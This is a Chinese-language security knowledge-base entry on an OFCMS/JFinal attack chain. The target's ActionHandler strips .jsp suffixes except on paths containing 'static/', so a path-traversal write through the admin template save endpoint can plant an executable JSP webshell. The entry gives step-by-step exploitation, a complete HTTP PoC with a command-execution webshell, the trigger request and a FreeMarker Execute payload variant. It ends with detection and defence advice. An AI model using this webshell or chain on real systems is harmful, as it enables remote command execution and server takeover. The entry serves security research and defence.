---
id: web-java-framework-jfinal-ofcms-actionhandler-suffix-strip-static-exclusion-webshell
title: OFCMS/JFinal ActionHandler 剥离 .jsp/.html/.json 后缀但 static/ 路径直接放行：任意文件写要把 webshell 落到 static 目录才被容器解析
type: scenario
domain: web
path: web/java/framework
technique: jfinal-actionhandler-suffix-strip-static-bypass-webshell
tags:
- java
- jfinal
- ofcms
- handler
- suffix-strip
- arbitrary-file-write
- webshell
- jsp
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1338
  verified_at: '2026-12-16T23:42:20+08:00'
  notes: 已对照原文核对：ActionHandler 的 suffix={.html,.jsp,.json}、exclusions=static/、isDisableAccess 的 getSuffix().contains()+replace 剥离、target.contains(exclusions) 直接 return，以及 TemplateController.save 的 res_path/dirs/file_name/file_content 无校验写入、file_name=../../static/jsp_shell.jsp 的 PoC 均与原文代码和请求一致；原文无图片（images=0）；dedup 判 new（related 为 JFinal denyAccessJsp 绕过与 OFCMS XXE，非同一 sink）；原文未给受影响版本，affected_versions 为空正确
url: /docs/web/java/framework/web-java-framework-jfinal-ofcms-actionhandler-suffix-strip-static-exclusion-webshell/
draft: false
kb_aliases:
- JFinal ActionHandler 后缀剥离
- OFCMS static 目录写 shell
- ActionHandler static exclusions
- 写 webshell 到 static 目录
- JFinal 模板写 shell 落点
---

## 一句话结论

OFCMS（基于 JFinal）的 `ActionHandler` 会把 `.html`、`.jsp`、`.json` 三种后缀从路由 target 上剥离（`isDisableAccess` 用 `replace(suffi,"")` 去掉，防止直接按后缀访问到文件），但 `target.contains("static/")` 时直接 `return` 不做处理；因此在拿到后台任意文件写（如 `TemplateController.save`）后，必须把 JSP webshell 写到 `static/` 目录下（如 `dirs=/`、`file_name=../../static/jsp_shell.jsp`），请求 `/static/jsp_shell.jsp` 时才会绕过后缀剥离、交给容器解析执行；写在其它的 `.jsp` 会被剥掉 `.jsp` 后缀而无法执行。

## 原理

- **后缀剥离逻辑**：`ActionHandler extends Handler`，字段 `private String[] suffix = { ".html", ".jsp", ".json" };`、`public static final String exclusions = "static/";`。`handle()` 开头：
  ```java
  if (target.contains(exclusions)) {
      return;
  }
  target = isDisableAccess(target);
  ...
  next.handle(target, request, response, isHandled);
  ```
  `isDisableAccess` 对每个后缀判断 `getSuffix(target).contains(suffix[i])`，命中就 `return target.replace(suffi, "")` 把后缀删掉再交给后续 Handler。
- **为什么剥离后缀会让 webshell 失效**：JFinal 的路由/Handler 链按去掉后缀的 target 匹配 Action；请求 `/xxx/shell.jsp` 会被改写成 `/xxx/shell` 去走 JFinal 的 action 映射，而不是由 Servlet 容器按 `.jsp` 扩展名交给 JSP 引擎编译执行。攻击者写进 Web 目录的 JSP 因此“看得见但执行不了”。
- **static/ 例外**：`target.contains("static/")` 时 `handle` 直接 return，既不改写 target 也不走 `next.handle`，请求落回容器默认处理（Tomcat 的 DefaultServlet/JspServlet），`.jsp` 扩展名得以保留并被正常解析。于是 webshell 只需落到任意 URL 含 `static/` 的目录即可（OFCMS 前端静态目录正是可写的 web 路径）。
- **写入原语配合**：OFCMS 后台 `POST /admin/cms/template/save.json` 的 `TemplateController.save` 对 `res_path`、`dirs`、`file_name`、`file_content` 无校验，`new File(pathFile, fileName)` + `FileUtils.writeString` 直接落盘（`file_content` 只把 `&lt;`/`&gt;` 还原为 `<`/`>`），用 `file_name=../../static/jsp_shell.jsp` 穿越到 static 目录写 JSP 内容。
- **影响**：拥有后台会话（或配合无 CSRF Token 跨站表单借管理员会话）即可在 static 目录落 JSP webshell 并执行系统命令。

## 触发条件

- 目标为 OFCMS（或使用同类 JFinal `ActionHandler` 后缀剥离+static 例外实现）且存在可穿越的任意文件写（模板保存 `save.json` 等）。
- 攻击者持有后台会话，或可通过 CSRF 借已登录管理员会话发起保存请求。
- 写入路径包含 `static/`（或能落进静态资源目录），且该目录下文件请求会被容器按 JSP 解析。
- Web 目录可写、JSP 引擎正常。

## 利用步骤

1. 确认框架为 JFinal/OFCMS，`ActionHandler` 中存在 `suffix={".html",".jsp",".json"}`、`exclusions="static/"` 的剥离逻辑（源码/反编译）。
2. 以管理员身份（或 CSRF）请求 `POST /admin/cms/template/save.json`：`res_path=res`、`dirs=/`、`file_name=../../static/jsp_shell.jsp`、`file_content` 为 JSP webshell（`<`/`>` 用 `&lt;`/`&gt;` 或直接写均可被还原）。
3. 确认响应成功；访问 `GET /static/jsp_shell.jsp?pwd=xxx&i=id` 触发 JSP 解析与命令执行。
4. 若请求被拦或 404：核对 `file_name` 穿越层数与 static 目录相对位置，确认 URL 中确实含 `static/` 段（必要时用 `/static/../static/` 等仍含该子串的路径）。

## PoC

```http
POST /ofcms_admin_war/admin/cms/template/save.json HTTP/1.1
Host: target:8080
Content-Type: application/x-www-form-urlencoded
Cookie: JSESSIONID=<admin-session>

file_path=&dirs=%2F&res_path=res&file_name=../../static/jsp_shell.jsp&file_content=<%
  if("pwd".equals(request.getParameter("pwd"))){
    java.io.InputStream in = Runtime.getRuntime().exec(request.getParameter("i")).getInputStream();
    int a = -1; byte[] b = new byte[2048];
    out.print("<pre>");
    while((a=in.read(b))!=-1){ out.println(new String(b)); }
    out.print("</pre>");
  }
%>
```

```http
GET /ofcms_admin_war/static/jsp_shell.jsp?pwd=pwd&i=id HTTP/1.1
Host: target:8080
```

```text
# 若写成 /upload/shell2.jsp 或 web 根 /shell.jsp（URL 不含 static/），
# ActionHandler 会把 .jsp 后缀剥离，请求无法由 JSP 引擎执行
```

## 变体与关联

- 变体：路径任意位置含 `static/` 即命中 `return`（`target.contains(exclusions)` 是子串判断），`/static/../static/shell.jsp` 等仍满足条件。
- 变体：若只能写模板目录，可改写 FreeMarker 模板为 `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` 走模板渲染执行（需模板引擎按模板解析）。
- 关联：[[web-generic-file-inclusion-ofcms-template-read-write-path-traversal]]（OFCMS 模板管理的读/写穿越原语）、[[web-generic-csrf-ofcms-template-save-arbitrary-file-write]]（无 CSRF Token 借管理员会话触发同一 save）、[[web-java-framework-jfinal-denyaccessjsp-url-encoding-bypass]]（JFinal 另一条 .jsp 访问限制绕过：URL 编码扩展名）。
- 边界：目标 Handler 未改写成该 static 例外逻辑、容器对静态目录禁止 JSP 解析、或写目录无权限时链不成立。

## 检测与防御

- 检测：`template/save.json` 请求的 `file_name` 含 `..`/`static/`/`.jsp`；static 等静态目录出现新增 `.jsp`；对 `static/*.jsp` 的访问 200 并带命令参数。
- 防御：save 接口做路径规范化（`getCanonicalPath()` 必须位于模板根内）与扩展名白名单；Handler 剥离后缀后应拒绝 `.jsp` 类请求而不是放行；静态目录关闭 JSP 脚本解析（Tomcat 中把 static 目录从 JSP Servlet 映射排除）；后台操作加 CSRF Token 与二次认证。
